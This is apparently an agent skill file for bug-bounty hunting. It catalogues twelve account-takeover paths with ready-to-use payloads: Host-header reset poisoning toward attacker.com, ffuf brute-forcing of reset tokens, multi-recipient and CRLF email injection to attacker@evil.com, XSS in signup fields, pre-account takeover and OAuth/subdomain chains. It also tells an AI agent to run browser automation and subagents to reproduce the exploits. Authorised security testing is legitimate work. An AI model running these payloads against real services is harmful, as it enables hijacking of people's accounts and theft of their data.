---
name: hunt-ato
sources: github, hackerone_public
description: "Hunt account takeover taxonomy — 12 distinct paths to ATO, plus chains. Paths: (1) password reset flaws (host header injection redirects token to attacker, predictable token, token leaked in referer, race condition on reset link), (2) email change without re-auth, (3) OAuth account-link CSRF, (4) MFA bypass (per hunt-mfa-bypass), (5) session-fixation, (6) JWT manipulation, (7) password change without step-up (chain with password oracle), (8) social-recovery question abuse, (9) SSO subdomain takeover, (10) signup flaws (email-change verification bypass, duplicate registration overwrite), (11) response manipulation, (12) shadow-account / pre-account takeover (claim a victim's unverified identifier before they sign up). Chain primitives: cookie theft + password oracle + missing step-up = persistent ATO; OAuth open redirect + redirect_uri = auth code theft = ATO; subdomain takeover at OAuth redirect_uri = ATO. Validate: actual account takeover demonstration on test account B from attacker A's session. Real paid examples for each path. Use when hunting ATO chains, when testing password reset / email change / MFA / OAuth / session, when chaining primitives toward Critical."
---
> ## READ COMPLETENESS (MANDATORY)
> This file may exceed the ~50 KB reader limit and be shown truncated.
> If the content below stops abruptly (or you cannot see the END-OF-SKILL
> marker at the bottom), continue reading from the cutoff via `offset`/`limit`
> until you reach that marker. Never test/payload/report before you have seen it.


## 13. ATO — ACCOUNT TAKEOVER TAXONOMY

### Path 1: Password Reset Poisoning
```bash
POST /forgot-password
Host: attacker.com          # or X-Forwarded-Host: attacker.com
email=victim@company.com
# Reset link sent to attacker.com/reset?token=XXXX
```

### Path 2: Reset Token in Referrer Leak
```
GET /reset-password?token=ABC123
→ page loads: <script src="https://analytics.com/track.js">
→ Referer: https://target.com/reset-password?token=ABC123 sent to analytics
```

### Path 3: Predictable / Weak Reset Tokens
```bash
# Brute force 6-digit numeric token
ffuf -u "https://target.com/reset?token=FUZZ" \
     -w <(seq -w 000000 999999) -fc 404 -t 50

# Check token entropy: if base64, decode and check for timestamp, userid, email hash
# If token changes on each request but pattern persists = predictable
```

### Path 4: Token Not Expiring
```
Request token → wait 2 hours → still works? = bug
Request token #1 → request token #2 → use token #1 → still works? = bug
```

### Path 5: Email Parameter Injection (Multi-Recipient)
```
POST /api/v1/password_reset HTTP/1.1
Content-Type: application/json

{"email_address": ["victim@company.com", "attacker@evil.com"]}
```
Sends reset link to both — attacker captures the token.
Also test: email=victim@company.com&email=attacker@evil.com (parameter pollution)
Separator variants: victim@company.com,attacker@evil.com | victim@company.com%20attacker@evil.com | victim@company.com%00attacker@evil.com

### Path 6: Carbon Copy / BCC Injection via CRLF
```
POST /forgot-password HTTP/1.1
email=victim@company.com%0d%0acc:attacker@evil.com
```
If the backend shell-executes mail send, CRLF allows header injection → BCC the attacker.

### Path 7: Email Domain Validation Bypass
```
email=victim                          # no domain — may resolve to victim@company.com
email=victim@mail                     # no TLD — some parsers accept
"<svg/onload=alert(1)>"@company.com   # XSS if email is reflected
```

### Path 8: Password Change API Without Authorization
```
POST /api/changepass HTTP/1.1
Content-Type: application/json

{"email": "victim@company.com", "password": "attacker123"}
```
Direct ATO by changing victim's password without current credential check.

### Path 9: Response Manipulation
```
Original: HTTP/1.1 401 {"success": false}
Replace:  HTTP/1.1 200 {"success": true}
```
If the client trusts the response to show/hide the reset form → bypass.

### Path 10: Email Change Without Re-Auth
```bash
PUT /api/user/email
{"new_email": "attacker@evil.com"}   # no current_password required
```

### Path 11: Signup Feature Flaws

**1. Duplicate Registration / Account Overwrite**
- Register with email `victim@company.com` → logout → register again with same email but different password → may overwrite victim's account
- Test case variation: `victim@company.com` vs `Victim@company.com` (case sensitivity)

**2. Long String DoS in Signup Fields**
- Send 100,000+ character strings in name/password fields → may trigger 500 error due to CPU/memory exhaustion in hashing

**3. XSS in Username / Display Name**
- Payload: `<svg/onload=confirm(1)>` in username field
- Email field: `"><svg/onload=confirm(1)>"@x.y`
- Check if payload executes on profile page, admin panel, or user listing

**4. No Rate Limit on Signup**
- Use Burp Intruder with different emails → check for 200 OK on all attempts
- Impact: Database flooding with fake accounts

**5. Insufficient Email Verification Bypass**
- Sign up as `attacker@mail.com` → receive verification email (don't click)
- Check if app allows navigating to settings without verified email
- Change email to `victim@mail.com` → click old verification link from attacker inbox
- If victim's email gets verified → ATO without owning victim's email

**6. Path Overwrite / Username Hijacking**
- If profile accessible at `target.com/{username}`, try registering:
  - `index.php`, `signup.php`, `login.php`, `admin`, `api`, `static`, `assets`, `css`, `js`
  - May hijack legitimate pages, break routing, or take over login page

### Path 12: Shadow Account ATO (Pre-Account Takeover)
An attacker pre-creates an account with the VICTIM's identifier (email/phone) that the app does NOT verify — then claims the victim's identity when the victim later signs up/signs in.

**1. Identifier without verification**
- Register with victim's email → if the account is created active without email verification → attacker owns the identity before the victim ever signs up
- Attacker immediately: changes the password, adds a recovery email/phone, sets a 2FA seed, or links a social identity → when the victim finally registers, the attacker's session is silently merged/kept or the victim is logged into the attacker's existing account

**2. Claim-on-signin**
- Some apps auto-create an account at first social login. Attacker first logs in via Google with `victim@company.com` (attacker controls that Google ID's OAuth) → app creates shadow account → victim later logs in via email+password with same address → password login may be silently ignored or the account already claimed
- Variant: attacker registers victim's email via email-signup path, victim later uses Google SSO with that email → SSO links onto the attacker's shadow account

**3. Test matrix (register with victim identifier, then sign in as victim):**
```
# Register attacker@ -> attacker passes email verification? (probe)
# Register victim@company.com WITHOUT verification -> account active? (path 1)
# Login via Google victim@company.com -> shadow created? then password login same email -> merge?
# After attacker sets recovery email on shadow account, can attacker reset victim's real signup later?
```

**4. Impact:** full ATO of any victim whose identifier was pre-claimed; especially high-value when the app shows "account already exists, login with social" merging attacker+future victim data.

### ATO Priority Chain
- Critical: no-user-interaction ATO
- High: requires one email click OR existing session
- Medium: requires phishing + user interaction
- Low: requires attacker to be MitM

---

## Validate with headed browser

Before confirming exploitability, use the browser to validate in a real browser context. The AI Agent navigates a real Chromium instance to test client-side behavior that curl/Burp cannot simulate:

```bash
# Demo password reset poisoning: navigate to reset link from poisoned Host header
openswarm-browser "Go to https://target.com/reset?token=CAPTURED_TOKEN and verify the attacker-controlled domain (evil.com) appears in the page or redirect chain"

# Verify token leakage via referrer headers
openswarm-browser "Start at https://target.com, navigate to https://attacker.com, and check if sensitive tokens appear in the Referer header via browser devtools"

# Direct extraction (no API key needed)
openswarm-browser extract <url> "<js_expression>"
```

Use direct `navigate`/`extract` commands when no AI agent is needed. Use the AI Agent (requires API key) for autonomous multi-step validation.

## Validation Subagent

Before logging a finding, spawn a dedicated subagent to independently confirm exploitability:

1. Pass all evidence (URL, parameters, request/response, payload) to the subagent.
2. The subagent must independently reproduce the PoC — not just restate the hypothesis.
3. If blind/OOB is required, the subagent must start an interactsh listener and demonstrate out-of-band callback before the finding is logged.
4. Only after validation succeeds, capture evidence, assign severity, and log the finding.

This gate prevents false positives, hallucinated impact, and non-reproducible findings from entering the report.

## Related Skills & Chains

- **`hunt-idor`** — The most reliable ATO primitive that requires no email control and no race. Chain primitive: `PATCH /api/users/{victim_uid}` with attacker session + victim UID + `{"email":"attacker@evil.com"}` → trigger password reset → reset email arrives at attacker → full ATO with zero victim interaction (Critical path).
- **`hunt-mfa-bypass`** — Password reset / email change without re-auth is only Critical if it bypasses MFA too. Chain primitive: password-change endpoint accepts new password without current-password challenge AND without MFA step-up → cookie theft (XSS or token leak) + password oracle (timing diff on login) → set new password from stolen cookie → MFA-less ATO from any IP/device.
- **`hunt-oauth`** — OAuth misconfigurations are the highest-yield no-interaction ATO path. Chain primitive: OAuth `redirect_uri` validation accepts subdomain match (`*.target.com`) + `hunt-subdomain` reveals a dangling CNAME on `staging.target.com` → claim that subdomain on Heroku/S3 → host an OAuth callback there → victim clicks crafted authorize URL → code lands on attacker subdomain → exchange for token → ATO.
- **`hunt-misc`** — Host-header injection on password reset is the canonical Path 1 primitive. Chain primitive: `POST /forgot-password` with `Host: attacker.com` (or `X-Forwarded-Host`) → reset email constructs link from request Host header → link points to `attacker.com/reset?token=XXXX` → victim clicks → token leaked to attacker → ATO.
- **`security-arsenal`** — Pull the Password-Reset Bypass Tables for host-header variants (`X-Forwarded-Host`, `X-Host`, `X-HTTP-Host-Override`, dual-Host smuggling), token-entropy payloads (sequential numeric, time-based predictable), and the always-rejected list for "rate-limit on /forgot-password" reports.
- **`triage-validation`** — Run the Pre-Severity Gate before claiming Critical on an ATO that requires the victim to click a link AND enter credentials AND complete CAPTCHA. The reproducibility step (10-minute fresh-browser walkthrough on test account B from attacker A's session) is what separates Critical-paid from Self-XSS-tier rejected.

---

<!-- END-OF-SKILL v1.0 — If you cannot see this marker, you did NOT read the full file. Continue reading (offset/limit) until you reach it before any testing. -->


